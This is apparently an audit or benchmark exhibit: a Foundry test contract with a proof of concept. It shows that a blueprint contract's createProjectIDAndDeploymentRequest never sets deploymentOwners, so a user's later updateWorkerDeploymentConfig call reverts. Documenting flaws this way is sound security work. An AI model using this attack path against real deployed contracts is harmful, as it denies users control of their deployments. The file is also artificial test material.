// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xB0B);
        address worker = address(0xCAFE);

        // Admin enables the payment token so updateWorkerDeploymentConfig accepts it.
        blueprint.addPaymentAddress(address(mockToken));

        // Baseline: a request created through createAgentWithToken records deploymentOwners.
        bytes32 pid1 = keccak256("pid1");
        vm.prank(user);
        bytes32 req1 = blueprint.createAgentWithToken(
            pid1, "prop1", address(0), "url", address(mockToken)
        );
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid1, req1);

        bytes memory data1 = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), pid1, req1, "cfg1"
        );
        vm.prank(user);
        bool okBefore = _probe("updateConfig", address(blueprint), data1);

        // Attack path: createProjectIDAndDeploymentRequest never sets deploymentOwners.
        bytes32 pid2 = keccak256("pid2");
        vm.prank(user);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(pid2, "prop2", "url");
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid2, req2);

        bytes memory data2 = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), pid2, req2, "cfg2"
        );
        vm.prank(user);
        bool okAfter = _probe("updateConfig", address(blueprint), data2);

        assertTrue(okBefore, "baseline config update should succeed");
        assertFalse(okAfter, "config update should revert because deploymentOwners was never set");
    }
}
